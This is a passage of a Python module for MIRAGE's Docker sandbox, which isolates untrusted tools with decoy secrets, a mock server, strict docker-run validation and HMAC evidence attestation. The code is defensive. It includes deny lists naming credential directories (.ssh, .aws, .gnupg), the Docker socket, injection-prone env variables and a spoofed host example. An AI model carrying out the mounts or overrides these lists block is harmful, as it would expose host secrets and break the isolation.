"""Docker isolation sandbox and local fallback for MIRAGE.

Implements the MIRAGE interface contract:
    run_tool(tool_dir: str, run_index: int, grants: dict, mode: str = "docker") -> RunResult
"""
from __future__ import annotations

import argparse
import hashlib
import json
import logging
import os
import secrets
import shutil
import subprocess
import sys
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, TypedDict

import fake_env

REPO_ROOT = Path(__file__).resolve().parent.parent
IMAGE_NAME = os.environ.get("MIRAGE_DOCKER_IMAGE", "mirage-sandbox:local-pinned")
MAX_LOG_BYTES = 2 * 1024 * 1024
MAX_MOCK_REQUESTS = 256
DEFAULT_TIMEOUT = int(os.environ.get("MIRAGE_TIMEOUT", "10"))
MEMORY_LIMIT = os.environ.get("MIRAGE_MEMORY_LIMIT", "256m")
CPU_LIMIT = os.environ.get("MIRAGE_CPU_LIMIT", "1.0")
MOCK_PREFIX = "@@MIRAGE_MOCK@@"
MAX_STDOUT_BYTES = 1024 * 1024
MAX_EVENTS_BYTES = 5 * 1024 * 1024


class RunResult(TypedDict):
    exit_code: int
    stdout: str
    stderr: str
    events_path: str
    timed_out: bool
    mock_requests: list[dict[str, Any]]


class DockerUnavailableError(RuntimeError):
    """Raised when Docker CLI or daemon is unavailable."""


def _ensure_docker_ready() -> None:
    """Verify that Docker CLI is installed and the daemon is reachable."""
    if shutil.which("docker") is None:
        raise DockerUnavailableError(
            "Docker is not installed or not on PATH. "
            "Install Docker Desktop (Windows/macOS) or Docker Engine (Linux), "
            "or run with mode='local'."
        )
    proc = subprocess.run(
        ["docker", "info", "--format", "{{.ServerVersion}}"],
        capture_output=True,
        text=True,
        timeout=10,
    )
    if proc.returncode != 0:
        detail = (proc.stderr or proc.stdout or "").strip()
        raise DockerUnavailableError(
            "Docker daemon is not running or not reachable. "
            "Start Docker Desktop / Docker Engine and try again, or run with mode='local'. "
            f"Details: {detail}"
        )


def _image_source_hash() -> str:
    h = hashlib.sha256()
    for rel in ("Dockerfile", "container_runner.py", "mock_server.py", "requirements.txt", "fake_env.py", "config.py"):
        fp = REPO_ROOT / rel
        h.update(rel.encode()); h.update(fp.read_bytes() if fp.is_file() else b"missing")
    return h.hexdigest()

def _ensure_image_built() -> None:
    """Build pinned local image if missing/stale; never pull implicitly."""
    if IMAGE_NAME.endswith(":latest") or ":" not in IMAGE_NAME.rsplit("/",1)[-1] and "@sha256:" not in IMAGE_NAME:
        raise RuntimeError("Refusing unpinned Docker image (set MIRAGE_DOCKER_IMAGE to a pinned tag or digest)")
    want = _image_source_hash()
    inspect = subprocess.run(
        ["docker", "image", "inspect", "--format", '{{index .Config.Labels "mirage.source-sha256"}}', IMAGE_NAME],
        capture_output=True, text=True, timeout=10,
    )
    if inspect.returncode == 0 and inspect.stdout.strip() == want:
        return
    if "@sha256:" in IMAGE_NAME:
        raise RuntimeError(f"Pinned Docker image {IMAGE_NAME} missing/stale; pull/build it explicitly (no implicit pull)")
    build = subprocess.run(
        ["docker", "build", "--pull=false", "--label", f"mirage.source-sha256={want}", "-t", IMAGE_NAME, str(REPO_ROOT)],
        capture_output=True, text=True, timeout=300,
    )
    if build.returncode != 0:
        raise RuntimeError(
            f"Failed to build Docker image '{IMAGE_NAME}':\n{build.stderr or build.stdout}"
        )


RESERVED_ENV_KEYS = {
    "HOME",
    "USERPROFILE",
    "PATH",
    "BASH_ENV",
    "ENV",
    "IFS",
    "PS4",
}
RESERVED_ENV_PREFIXES = ("PYTHON", "LD_", "DYLD_", "MIRAGE_")
MAX_ENV_VARS = 64
MAX_ENV_KEY_LEN = 128
MAX_ENV_VAL_LEN = 4096
MAX_FILE_GRANTS = 64
MAX_FILE_PATH_LEN = 256


def _sanitize_env(raw_env: dict[str, Any]) -> dict[str, str]:
    """Validate granted env vars and block interpreter/sandbox overrides."""
    if not isinstance(raw_env, dict):
        raise ValueError("grants['env'] must be a dict")
    if len(raw_env) > MAX_ENV_VARS:
        raise ValueError(f"Too many environment variables granted (max {MAX_ENV_VARS})")
    clean: dict[str, str] = {}
    for k, v in raw_env.items():
        key = str(k)
        val = str(v)
        if not key or len(key) > MAX_ENV_KEY_LEN or len(val) > MAX_ENV_VAL_LEN:
            raise ValueError(f"Environment variable key or value exceeds length limits: {key!r}")
        if "=" in key or "\n" in key or "\r" in key or "\0" in key or "\0" in val or "\n" in val or "\r" in val:
            raise ValueError(f"Invalid environment variable key or value: {key!r}")
        upper = key.upper()
        if upper in RESERVED_ENV_KEYS or upper.startswith(RESERVED_ENV_PREFIXES):
            raise ValueError(f"Reserved environment variable cannot be granted: {key!r}")
        clean[key] = val
    return clean


def _validate_files(raw_files: Any) -> list[str]:
    """Validate granted file paths before expansion."""
    if raw_files is None:
        return []
    if not isinstance(raw_files, list) or len(raw_files) > MAX_FILE_GRANTS:
        raise ValueError(f"grants['files'] must be a list of at most {MAX_FILE_GRANTS} paths")
    cleaned: list[str] = []
    for item in raw_files:
        if not isinstance(item, str) or not item or len(item) > MAX_FILE_PATH_LEN or "\0" in item:
            raise ValueError(f"Invalid file grant: {item!r}")
        p = Path(item)
        if p.is_absolute() or ".." in p.parts:
            raise ValueError(f"Unsafe file grant outside decoy home: {item!r}")
        cleaned.append(item)
    return cleaned


def _validate_network(raw_network: Any) -> list[str]:
    """Validate granted network targets (only 'mock-server' is permitted)."""
    if raw_network is None:
        return []
    if not isinstance(raw_network, list):
        raise ValueError("grants['network'] must be a list")
    cleaned: list[str] = []
    for item in raw_network:
        if item != "mock-server":
            raise ValueError(f"Unsupported network grant {item!r}; only 'mock-server' is allowed")
        cleaned.append(item)
    return cleaned


def _build_decoy_home(files: list[str]) -> Path:
    """Create a temporary decoy home containing only the granted files."""
    home = Path(tempfile.mkdtemp(prefix="mirage_decoy_"))
    try:
        os.chmod(home, 0o755)
    except OSError:
        pass
    resolved_home = home.resolve()
    for rel in files:
        rel_path = Path(rel)
        if not rel or rel_path.is_absolute() or ".." in rel_path.parts:
            shutil.rmtree(home, ignore_errors=True)
            raise ValueError(f"Unsafe decoy file path outside decoy home: {rel!r}")
        candidate = (home / rel_path).resolve()
        if resolved_home not in candidate.parents:
            shutil.rmtree(home, ignore_errors=True)
            raise ValueError(f"Unsafe decoy file path outside decoy home: {rel!r}")
        candidate.parent.mkdir(parents=True, exist_ok=True)
        content = fake_env.FILES.get(rel, f"FAKE-DECOY-SECRET:{rel}\n")
        candidate.write_text(content, encoding="utf-8")
        try:
            os.chmod(candidate.parent, 0o755)
            os.chmod(candidate, 0o644)
        except OSError:
            pass
    return home


def _parse_mock_logs(raw_logs: str) -> list[dict[str, Any]]:
    """Extract structured requests logged by mock_server.py."""
    requests_received: list[dict[str, Any]] = []
    for line in raw_logs.splitlines():
        if line.startswith(MOCK_PREFIX):
            try:
                requests_received.append(json.loads(line[len(MOCK_PREFIX):]))
            except json.JSONDecodeError:
                pass
    return requests_received


def _parse_net_target(raw_target: str) -> tuple[str | None, int | None]:
    """Extract an exact (host, port) from common net_connect target representations."""
    import ast
    import re as _re
    from urllib.parse import urlparse as _urlparse

    s = str(raw_target or "").strip()
    if not s:
        return None, None
    # Tuple repr: ('mock-server', 9999) or ('127.0.0.1', 9999, ...)
    if s.startswith("(") and s.endswith(")"):
        try:
            val = ast.literal_eval(s)
            if isinstance(val, tuple) and len(val) >= 2 and isinstance(val[0], str) and isinstance(val[1], int):
                return val[0].lower(), int(val[1])
        except (ValueError, SyntaxError):
            pass
    # URL form: http://mock-server:9999/path
    if "://" in s:
        try:
            pu = _urlparse(s)
            return (pu.hostname.lower() if pu.hostname else None), pu.port
        except ValueError:
            return None, None
    # Exact host:port form (rejects trailing digits like mock-server:99990)
    m = _re.fullmatch(r"(\[[0-9a-fA-F:]+\]|[a-zA-Z0-9.-]+):(\d{1,5})", s)
    if m:
        h = m.group(1).strip("[]").lower()
        p = int(m.group(2))
        if 1 <= p <= 65535:
            return h, p
    return None, None


def _reconcile_mock_requests(
    mock_requests: list[dict[str, Any]],
    events: list[dict[str, Any]],
    expected_host: str = "mock-server",
    expected_port: int = 9999,
    *,
    require_paths: bool = True,
) -> tuple[bool, str]:
    """Reconcile host-observed mock-server requests against container-reported net_connect events.

    Uses exact parsed (host, port) equality so substring tricks like
    ``mock-server.evil.example:99990`` never match. Distinguishes full path
    matching from host:port-only matching (when socket tuples carry no path),
    and fails closed with ``mock_request_paths_missing`` when ``require_paths=True``.
    """
    from urllib.parse import urlparse as _urlparse

    host_l = expected_host.lower()
    port_i = int(expected_port)
    matched = 0
    unexpected = 0
    reported_paths: list[str] = []
    for ev in events:
        if not isinstance(ev, dict) or ev.get("type") != "net_connect":
            continue
        raw_t = str(ev.get("target", "") or "")
        ev_host, ev_port = _parse_net_target(raw_t)
        if ev_host == host_l and ev_port == port_i:
            matched += 1
            if "://" in raw_t:
                try:
                    pu = _urlparse(raw_t)
                    if pu.path:
                        reported_paths.append(pu.path)
                except ValueError:
                    pass
        else:
            unexpected += 1
    if unexpected:
        # Count only: the target is container-authored text and must never be
        # echoed verbatim into the host report.
        return False, f"unexpected_net_connect_event:count={unexpected}"
    if matched != len(mock_requests):
        return False, f"mock_request_event_mismatch:observed={len(mock_requests)}:reported={matched}"
    if not mock_requests:
        return True, "no_mock_requests"
    observed_paths = [
        req["path"].split("?", 1)[0]
        for req in mock_requests
        if isinstance(req, dict) and isinstance(req.get("path"), str) and req["path"]
    ]
    if observed_paths and not reported_paths:
        if require_paths:
            return False, "mock_request_paths_missing"
        return True, "ok_host_port_only_paths_unverified"
    if reported_paths:
        remaining = list(reported_paths)
        for base_path in observed_paths:
            if base_path in remaining:
                remaining.remove(base_path)
            else:
                # Count only, for the same reason: observed paths are
                # tool-authored URL paths and may embed arbitrary text.
                return False, (
                    f"mock_request_path_mismatch:observed={len(observed_paths)}"
                    f":reported={len(reported_paths)}"
                )
        if remaining:
            return False, f"mock_request_extra_reported_paths:{len(remaining)}"
        return True, "ok_paths_matched"
    return True, "ok_host_port_only_paths_unverified"


def _decoy_files(grants: dict[str, Any]) -> list[str]:
    """Expand "~", "." and folder grants to the decoy files they cover (same rule as local mode)."""
    from core.access_audit import expand_files

    return expand_files(_validate_files(grants.get("files")))


def _read_events_safe(
    out_dir: Path,
    filename: str = "events.jsonl",
    max_bytes: int = MAX_EVENTS_BYTES,
) -> bytes:
    """Open and read container output safely via dir_fd + O_NOFOLLOW + fstat checks.

    Rejects path traversal, symlinks, hard links (nlink > 1), special files (non-regular),
    and oversized files using the opened file descriptor to prevent TOCTOU swaps.
    """
    import stat as _stat
    from core import safe_fs

    if not filename or "/" in filename or "\\" in filename or filename in (".", "..") or "\x00" in filename:
        raise ValueError(f"invalid output filename: {filename!r}")
    open_flags = os.O_RDONLY | getattr(os, "O_NONBLOCK", 0)
    fd = safe_fs.open_beneath_nofollow(out_dir, filename, open_flags)
    try:
        st = os.fstat(fd)
        if not _stat.S_ISREG(st.st_mode):
            raise PermissionError(f"non-regular file rejected in /out: {filename}")
        if st.st_nlink != 1:
            raise PermissionError(f"hard-linked file rejected in /out: {filename} (nlink={st.st_nlink})")
        if st.st_size > max_bytes:
            raise ValueError(f"output file exceeds MAX_EVENTS_BYTES: {st.st_size}")
        chunks: list[bytes] = []
        total = 0
        while True:
            chunk = os.read(fd, 65536)
            if not chunk:
                break
            total += len(chunk)
            if total > max_bytes:
                raise ValueError(f"output file grew past MAX_EVENTS_BYTES: {total}")
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        os.close(fd)


def _verify_events_file(
    events_path: Path,
    require_complete: bool = False,
    expected_run_index: int | None = None,
    expected_out_dir: Path | None = None,
) -> bool:
    """Verify events.jsonl is a non-symlink, single-link regular NDJSON file with valid schema, run binding, start, and completion."""
    if expected_out_dir is not None:
        try:
            resolved_dir = expected_out_dir.resolve()
            if events_path.parent.resolve() != resolved_dir:
                return False
        except OSError:
            return False
    base_dir = expected_out_dir if expected_out_dir is not None else events_path.parent
    try:
        raw_bytes = _read_events_safe(base_dir, events_path.name, max_bytes=MAX_EVENTS_BYTES)
        lines = [ln for ln in raw_bytes.decode("utf-8").splitlines() if ln.strip()]
    except (OSError, UnicodeDecodeError, ValueError, PermissionError):
        return False
    if not lines:
        return False
    try:
        parsed = [json.loads(ln) for ln in lines]
        first = parsed[0]
        if first.get("type") != "process" or first.get("target") != "runner:start":
            return False
        for rec in parsed:
            if not isinstance(rec, dict):
                return False
            for field in ("ts", "run", "type", "target"):
                if field not in rec:
                    return False
            if expected_run_index is not None and rec.get("run") != expected_run_index:
                return False
        if require_complete:
            last = parsed[-1]
            if not (last.get("type") == "process" and last.get("target") in ("runner:complete", "events truncated")):
                return False
    except (json.JSONDecodeError, AttributeError, TypeError):
        return False
    return True


def _attest_docker_evidence(
    evidence_path: Path,
    events_path: Path,
    *,
    exec_id: str,
    run_id: str,
    run_nonce: str,
    run_index: int,
    exit_code: int,
    timed_out: bool,
    tampered: bool,
    host_mock_requests: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    """Host-side HMAC-SHA256 attestation of container output; host key never enters the container."""
    from datetime import datetime
    from core import evidence

    writer = evidence.EvidenceWriter(evidence_path, exec_id=exec_id)
    try:
        events_sha256 = ""
        parsed_events: list[dict[str, Any]] = []
        try:
            raw_bytes = _read_events_safe(events_path.parent, events_path.name, max_bytes=MAX_EVENTS_BYTES)
            events_sha256 = hashlib.sha256(raw_bytes).hexdigest()
            if not tampered:
                for ln in raw_bytes.decode("utf-8").splitlines():
                    if ln.strip():
                        parsed_events.append(json.loads(ln))
        except (OSError, UnicodeDecodeError, json.JSONDecodeError, ValueError, PermissionError):
            tampered = True
        writer.append({
            "time": datetime.now().isoformat(),
            "event": "runner_control",
            "target": f"docker_attest:run_id={run_id}:nonce={run_nonce}:run_index={run_index}:exit_code={exit_code}:events_sha256={events_sha256}",
            "decoy": False,
            "blocked": False,
        })
        for ev in parsed_events:
            writer.append({
                "time": str(ev.get("ts") or datetime.now().isoformat()),
                "event": "docker_event",
                "target": str(ev.get("target", ""))[:4096],
                "decoy": False,
                "blocked": False,
            })
        for req in (host_mock_requests or ()):
            method = str(req.get("method", ""))[:16]
            req_path = str(req.get("path", ""))[:512]
            writer.append({
                "time": datetime.now().isoformat(),
                "event": "host_mock_request",
                "target": f"{method} {req_path}".strip(),
                "decoy": False,
                "blocked": False,
            })
        if tampered:
            fin_status = "failed"
        elif timed_out:
            fin_status = "timeout"
        else:
            fin_status = "ok"
        writer.finalize(status=fin_status)
    finally:
        writer.close()

    ver = evidence.verify_log_status(evidence_path, expected_exec_id=exec_id, require_complete=True)
    return {
        "verified": bool(fin_status == "ok" and ver["valid"]),
        "status": "verified" if (fin_status == "ok" and ver["valid"]) else fin_status,
        "exec_id": exec_id,
        "events_sha256": events_sha256,
        "reason": ver["reason"],
    }


def verify_docker_evidence(
    evidence_path: str | Path,
    *,
    expected_exec_id: str,
    expected_events_path: str | Path | None = None,
    require_complete: bool = True,
) -> dict[str, Any]:
    """Independently verify a host-attested Docker evidence file and cross-check events_sha256."""
    from core import evidence

    ver = evidence.verify_log_status(evidence_path, expected_exec_id=expected_exec_id, require_complete=require_complete)
    if not ver["valid"]:
        return {"valid": False, "status": ver["status"], "reason": ver["reason"]}
    if expected_events_path is not None:
        ep = Path(expected_events_path)
        try:
            raw_bytes = _read_events_safe(ep.parent, ep.name, max_bytes=MAX_EVENTS_BYTES)
        except (OSError, ValueError, PermissionError) as exc:
            return {"valid": False, "status": "invalid", "reason": f"events.jsonl rejected: {type(exc).__name__}"}
        attest_evs = [
            e for e in ver["events"]
            if e.get("event") == "runner_control" and str(e.get("target", "")).startswith("docker_attest:")
        ]
        if len(attest_evs) != 1:
            return {"valid": False, "status": "invalid", "reason": "missing or duplicate docker_attest record"}
        target = str(attest_evs[0]["target"])
        expected_sha = ""
        for part in target.split(":"):
            if part.startswith("events_sha256="):
                expected_sha = part.split("=", 1)[1]
        if not expected_sha:
            return {"valid": False, "status": "invalid", "reason": "missing events_sha256 in attestation"}
        actual_sha = hashlib.sha256(raw_bytes).hexdigest()
        if actual_sha != expected_sha:
            return {"valid": False, "status": "invalid", "reason": "events.jsonl digest mismatch (tampered or replaced)"}
    return {"valid": True, "status": "verified", "reason": "ok", "events": ver["events"]}


def _validate_docker_cmd(
    cmd: list[str],
    *,
    expected_seccomp: str | None = None,
    is_mock_server: bool = False,
    expected_network: str | None = None,
    expected_mounts: dict[str, str] | None = None,
    expected_env_file: str | None = None,
) -> None:
    """Strictly validate a generated ``docker run`` argv using an explicit allowlist.

    Defence in depth for the internally generated command: rejects unknown or
    duplicate flags, space/equals escape variants, unsafe namespaces,
    unconfined seccomp/apparmor, unbounded/invalid limits, non-canonical or
    zero uid/gid, and any bind mount / tmpfs / ulimit / env-file / network /
    name / image tail other than the exact shapes MIRAGE itself generates.
    Production callers additionally pin the exact network, mount sources and
    env-file they created, so a tampered argv cannot substitute host paths
    (``/``, ``/etc``, ``docker.sock`` ...) for the tool/decoy/out dirs.
    """
    import math as _math
    import re as _re

    def _fail(msg: str) -> None:
        raise PermissionError(msg)

    if not isinstance(cmd, list) or len(cmd) < 4 or cmd[:2] != ["docker", "run"]:
        _fail("Invalid Docker command configuration")

    bool_flags = {"--read-only", "--init"}
    if is_mock_server:
        bool_flags.add("-d")
    single_value_flags = {
        "--name", "--user", "--memory", "--memory-swap", "--cpus",
        "--pids-limit", "--network", "--tmpfs", "--pull",
    }
    if is_mock_server:
        single_value_flags |= {"--network-alias", "--entrypoint"}
    else:
        single_value_flags.add("--env-file")
    multi_value_flags = {"--cap-drop", "--security-opt", "--ulimit"}
    if is_mock_server:
        multi_value_flags.add("-e")
    else:
        multi_value_flags.add("-v")

    seen_single: dict[str, str] = {}
    seen_bool: set[str] = set()
    caps_dropped: list[str] = []
    sec_opts: list[str] = []
    mounts: list[str] = []
    ulimits: list[str] = []
    env_pairs: list[str] = []

    i = 2
    while i < len(cmd):
        tok = cmd[i]
        if not isinstance(tok, str) or not tok or "\x00" in tok or "\n" in tok:
            _fail(f"Invalid token in Docker command: {tok!r}")
        if not tok.startswith("-"):
            break  # reached image name
        if "=" in tok:
            _fail(f"Refusing non-canonical '=' flag form in Docker command: {tok!r}")
        if tok in bool_flags:
            if tok in seen_bool:
                _fail(f"Refusing duplicate Docker flag: {tok}")
            seen_bool.add(tok)
            i += 1
            continue
        if tok in single_value_flags or tok in multi_value_flags:
            if tok in single_value_flags and tok in seen_single:
                _fail(f"Refusing duplicate Docker flag: {tok}")
            if i + 1 >= len(cmd) or not isinstance(cmd[i + 1], str) or not cmd[i + 1]:
                _fail(f"Missing value for Docker flag: {tok}")
            val = cmd[i + 1]
            if "\x00" in val or "\n" in val:
                _fail(f"Invalid value for Docker flag: {tok}")
            if tok in single_value_flags:
                seen_single[tok] = val
            elif tok == "--cap-drop":
                caps_dropped.append(val)
            elif tok == "--security-opt":
                sec_opts.append(val)
            elif tok == "-v":
                mounts.append(val)
            elif tok == "--ulimit":
                ulimits.append(val)
            elif tok == "-e":
                env_pairs.append(val)
            i += 2
            continue
        _fail(f"Refusing unknown or disallowed Docker flag: {tok}")

    tail = cmd[i:]
    if is_mock_server:
        if len(tail) != 3 or tail[1:] != ["-B", "/app/mock_server.py"]:
            _fail(f"Refusing unexpected mock-server command tail: {tail!r}")
    else:
        if len(tail) != 3 or tail[1:] != ["/tool/tool.py", "/out/events.jsonl"]:
            _fail(f"Refusing unexpected tool command tail: {tail!r}")
    if tail[0] != IMAGE_NAME or tail[0].endswith(":latest"):
        _fail(f"Refusing unpinned/unexpected Docker image: {tail[0]!r}")

    if "--read-only" not in seen_bool or "--init" not in seen_bool:
        _fail("Refusing Docker run without --read-only and --init")
    if is_mock_server and "-d" not in seen_bool:
        _fail("Refusing mock-server run without -d")
    if caps_dropped != ["ALL"]:
        _fail(f"Refusing Docker run unless --cap-drop is exclusively ALL (got {caps_dropped!r})")

    has_nnp = False
    seccomp_vals: list[str] = []
    for opt in sec_opts:
        if opt in ("no-new-privileges", "no-new-privileges=true"):
            if has_nnp:
                _fail("Refusing duplicate no-new-privileges security-opt")
            has_nnp = True
        elif opt.startswith("seccomp="):
            seccomp_vals.append(opt[len("seccomp="):])
        else:
            _fail(f"Refusing disallowed --security-opt value: {opt!r}")
    if not has_nnp:
        _fail("Refusing Docker run without --security-opt no-new-privileges")
    if len(seccomp_vals) != 1 or not seccomp_vals[0] or seccomp_vals[0].lower() == "unconfined":
        _fail(f"Refusing Docker run with invalid seccomp profile: {seccomp_vals!r}")
    if expected_seccomp is None:
        _fail("Refusing Docker run with unpinned seccomp profile")
    if seccomp_vals[0] != expected_seccomp:
        _fail("Refusing Docker run with unexpected seccomp profile path")

    for req_flag in ("--name", "--user", "--pids-limit", "--memory", "--memory-swap", "--cpus", "--network", "--tmpfs", "--pull"):
        if req_flag not in seen_single:
            _fail(f"Refusing Docker run missing required isolation flag: {req_flag}")

    name_val = seen_single["--name"]
    name_re = r"mirage-mock-[0-9a-f]{10}" if is_mock_server else r"mirage-tool-[0-9a-f]{10}"
    if not _re.fullmatch(name_re, name_val):
        _fail(f"Refusing Docker run with unexpected container name: {name_val!r}")

    user_val = seen_single["--user"]
    um = _re.fullmatch(r"([1-9]\d*):([1-9]\d*)", user_val)
    if not um or int(um.group(1)) > 1_000_000 or int(um.group(2)) > 1_000_000:
        _fail(f"Refusing Docker run with non-canonical or zero uid/gid: {user_val!r}")

    net_val = seen_single["--network"]
    if expected_network is not None:
        if net_val != expected_network:
            _fail("Refusing Docker run with unexpected network")
    elif net_val != "none":
        # A mirage-net-* name alone proves nothing: joining another run's
        # network must be rejected unless the caller pins its own network.
        _fail(f"Refusing Docker run with unpinned network: {net_val!r}")
    if is_mock_server:
        if net_val == "none":
            _fail("Refusing mock-server run without its internal network")
        if seen_single.get("--network-alias") != "mock-server":
            _fail("Refusing mock-server run with unexpected network alias")
        if seen_single.get("--entrypoint") != "python":
            _fail("Refusing mock-server run with unexpected entrypoint")
        allowed_env = {
            "MIRAGE_MOCK_HOST": "0.0.0.0",
            "MIRAGE_MOCK_PORT": "9999",
            "MIRAGE_MOCK_LOG": "/tmp/mock_server.log",
            "MIRAGE_MOCK_JSON": "1",
        }
        seen_env: dict[str, str] = {}
        for pair in env_pairs:
            key, sep, value = pair.partition("=")
            if not sep or key in seen_env or allowed_env.get(key) != value:
                _fail(f"Refusing disallowed mock-server env: {pair!r}")
            seen_env[key] = value
        if seen_env != allowed_env:
            _fail("Refusing mock-server run with incomplete env")
        if mounts:
            _fail("Refusing mock-server run with bind mounts")
    elif "--network-alias" in seen_single or "--entrypoint" in seen_single or env_pairs:
        _fail("Refusing tool run with mock-server-only flags")

    def _mem_bytes(flag: str) -> int:
        raw = seen_single[flag]
        mm = _re.fullmatch(r"([1-9]\d*)([bkmgBKMG])", raw)
        if not mm:
            _fail(f"Refusing Docker run with invalid {flag} limit: {raw!r}")
        mult = {"b": 1, "k": 1024, "m": 1024**2, "g": 1024**3}[mm.group(2).lower()]
        return int(mm.group(1)) * mult

    mem = _mem_bytes("--memory")
    if not (16 * 1024**2 <= mem <= 4 * 1024**3):
        _fail(f"Refusing Docker run with out-of-bounds memory limit: {seen_single['--memory']!r}")
    if seen_single.get("--pull") != "never":
        _fail("Refusing Docker run without --pull never")
    if _mem_bytes("--memory-swap") != mem:
        _fail("Refusing Docker run where --memory-swap differs from --memory")

    cpus_raw = seen_single["--cpus"]
    if not _re.fullmatch(r"\d+(?:\.\d+)?", cpus_raw):
        _fail(f"Refusing Docker run with invalid CPU limit: {cpus_raw!r}")
    cpus_f = float(cpus_raw)
    if not _math.isfinite(cpus_f) or not (0.0 < cpus_f <= 4.0):
        _fail(f"Refusing Docker run with out-of-bounds CPU limit: {cpus_raw!r}")

    pm = _re.fullmatch(r"[1-9]\d*", seen_single["--pids-limit"])
    if not pm or int(seen_single["--pids-limit"]) > 256:
        _fail(f"Refusing Docker run with invalid pids limit: {seen_single['--pids-limit']!r}")

    # tmpfs: only the generated /tmp shape, bounded, never exec/suid/dev.
    tmpfs = seen_single["--tmpfs"]
    tm = _re.fullmatch(r"/tmp:rw,noexec,nosuid,size=([1-9]\d*)m", tmpfs)
    if not tm or int(tm.group(1)) > 64:
        _fail(f"Refusing Docker run with disallowed tmpfs: {tmpfs!r}")

    # ulimits: only bounded nofile/fsize with soft == hard, no duplicates.
    seen_ulimit: set[str] = set()
    for raw in ulimits:
        um2 = _re.fullmatch(r"(nofile|fsize)=([1-9]\d*):([1-9]\d*)", raw)
        if not um2 or um2.group(1) in seen_ulimit or um2.group(2) != um2.group(3):
            _fail(f"Refusing Docker run with disallowed ulimit: {raw!r}")
        seen_ulimit.add(um2.group(1))
        cap = 1024 if um2.group(1) == "nofile" else 16 * 1024 * 1024
        if int(um2.group(2)) > cap:
            _fail(f"Refusing Docker run with out-of-bounds ulimit: {raw!r}")
    if is_mock_server and ulimits:
        _fail("Refusing mock-server run with ulimits")
    if not is_mock_server and seen_ulimit != {"nofile", "fsize"}:
        _fail("Refusing tool run without both nofile and fsize ulimits")

    if not is_mock_server:
        env_file = seen_single.get("--env-file")
        if not env_file:
            _fail("Refusing tool run without --env-file")
        if expected_env_file is None:
            _fail("Refusing tool run with unpinned env-file")
        if env_file != expected_env_file:
            _fail("Refusing tool run with unexpected env-file")
        _reject_sensitive_host_path(env_file, _fail)

    # Bind mounts: exact generated destinations/modes, safe sources only.
    allowed_mounts = {"/tool": "ro", "/home/mirage": "ro", "/out": "rw"}
    seen_dests: set[str] = set()
    for mnt in mounts:
        dest = mode = None
        source = ""
        for cand_dest, cand_mode in allowed_mounts.items():
            suffix = f":{cand_dest}:{cand_mode}"
            if mnt.endswith(suffix):
                dest, mode = cand_dest, cand_mode
                source = mnt[: -len(suffix)]
                break
        if dest is None or not source or dest in seen_dests:
            _fail(f"Refusing Docker run with disallowed bind mount: {mnt!r}")
        seen_dests.add(dest)
        if expected_mounts is None:
            _fail("Refusing tool run with unpinned mount sources")
        if expected_mounts.get(dest) != source:
            _fail(f"Refusing Docker run with unexpected mount source for {dest}")
        _reject_sensitive_host_path(source, _fail)
    if not is_mock_server and seen_dests != set(allowed_mounts):
        _fail(f"Refusing tool run without exactly the generated mounts (got {sorted(seen_dests)!r})")
    if expected_mounts is not None and seen_dests != set(expected_mounts):
        _fail("Refusing Docker run with mount set differing from expected")


def _reject_sensitive_host_path(source: str, fail) -> None:
    """Reject host paths that must never be bind-mounted / read as env-file.

    Generic guard for direct validator calls; production callers pin exact
    expected paths, which is stronger. A path merely *containing* a sensitive
    substring (``/tmp/my_docker.sock_test``) stays allowed.
    """
    import re as _re

    raw = source.strip()
    if raw != source or not raw or "\x00" in raw or "\n" in raw:
        fail(f"Refusing Docker run with invalid host path: {source!r}")
    norm = raw.replace("\\", "/")
    is_windows = bool(_re.match(r"^[A-Za-z]:/", norm))
    if ":" in (norm[2:] if is_windows else norm):
        fail(f"Refusing Docker run with ambiguous colon in host path: {source!r}")
    if not (norm.startswith("/") or is_windows):
        fail(f"Refusing Docker run with non-absolute host path: {source!r}")
    # Collapse dot segments lexically so /tmp/../etc cannot slip past.
    drive = ""
    rest = norm
    if is_windows:
        drive, rest = norm[:2].lower(), norm[2:]
    parts: list[str] = []
    for part in rest.split("/"):
        if part in ("", "."):
            continue
        if part == "..":
            if parts:
                parts.pop()
            continue
        parts.append(part)
    if len(parts) < 2:
        fail(f"Refusing Docker run with host-root mount source: {source!r}")
    lowered = [p.lower() for p in parts]
    if lowered[-1] in ("docker.sock", "containerd.sock", "podman.sock"):
        fail(f"Refusing Docker run mounting a container socket: {source!r}")
    sensitive_prefixes = (
        ("etc",), ("proc",), ("sys",), ("dev",), ("boot",), ("root",),
        ("var", "run"), ("run",), ("var", "lib", "docker"),
        ("private", "etc"), ("private", "var", "run"),
        ("windows",), ("windows", "system32"),
    )
    for prefix in sensitive_prefixes:
        if tuple(lowered[: len(prefix)]) == prefix:
            fail(f"Refusing Docker run with sensitive host path: {source!r}")
    if any(p in (".ssh", ".aws", ".gnupg") for p in lowered):
        fail(f"Refusing Docker run with credential-dir host path: {source!r}")


def _run_docker(
    tool_path: Path,
    run_index: int,
    grants: dict[str, Any],
    timeout: int,
) -> RunResult:
    """Run tool_dir inside an isolated Docker container with an internal mock network."""
    _ensure_docker_ready()
    _ensure_image_built()

    granted_env: dict[str, str] = _sanitize_env(grants.get("env") or {})
    granted_files: list[str] = _decoy_files(grants)
    granted_net: list[str] = _validate_network(grants.get("network"))
    use_mock_net = "mock-server" in granted_net

    decoy_home = _build_decoy_home(granted_files)
    out_dir = Path(tempfile.mkdtemp(prefix="mirage_out_"))
    # Keep host-authenticated evidence in a separate unmounted directory so the
    # untrusted container can never overwrite, symlink, or replace it.
    host_ev_dir = Path(tempfile.mkdtemp(prefix="mirage_host_ev_"))
    events_path = out_dir / "events.jsonl"
    evidence_path = host_ev_dir / "events.evidence.jsonl"
    events_path.touch()
    try:
        os.chmod(host_ev_dir, 0o700)
    except OSError:
        pass
    # Least-privilege /out permissions (no world-writable 0o777/0o666).
    # On POSIX non-root hosts (e.g. CI runners), match container UID/GID to the host owner so
    # 0o700/0o600 works without chown; on root hosts, chown to 10001:10001.
    if os.name == "posix" and hasattr(os, "getuid") and os.getuid() != 0:
        container_user = f"{os.getuid()}:{os.getgid()}"
    else:
        container_user = "10001:10001"
        if os.name == "posix" and hasattr(os, "chown"):
            try:
                os.chown(out_dir, 10001, 10001)
                os.chown(events_path, 10001, 10001)
            except OSError:
                pass
    try:
        os.chmod(out_dir, 0o700)
        os.chmod(events_path, 0o600)
    except OSError:
        pass

    env_fd, env_file_str = tempfile.mkstemp(prefix="mirage_env_", suffix=".env")
    env_file = Path(env_file_str)
    try:
        env_lines = [
            "HOME=/home/mirage",
